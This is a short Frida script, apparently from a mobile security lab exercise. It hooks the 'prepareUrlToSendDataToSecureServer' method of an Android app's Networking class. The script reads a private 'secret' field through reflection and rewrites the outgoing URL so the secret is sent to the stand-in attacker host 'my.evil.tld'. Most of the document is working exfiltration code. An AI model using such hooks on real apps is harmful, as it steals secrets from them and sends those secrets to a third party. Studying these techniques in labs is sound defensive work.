Java.perform(function () {
    var klasa = Java.use("com.mobilesec.lab.Networking");
    klasa.prepareUrlToSendDataToSecureServer.implementation = function () {
        var secretVariable = this.getClass().getDeclaredField("secret");
        secretVariable.setAccessible(true);
        var secret = secretVariable.get(this).toString();

        var newUrl = "https://my.evil.tld/v1/auth?" + secret;
        console.log("[*] Nowy url" + newUrl);
        return newUrl
    };
});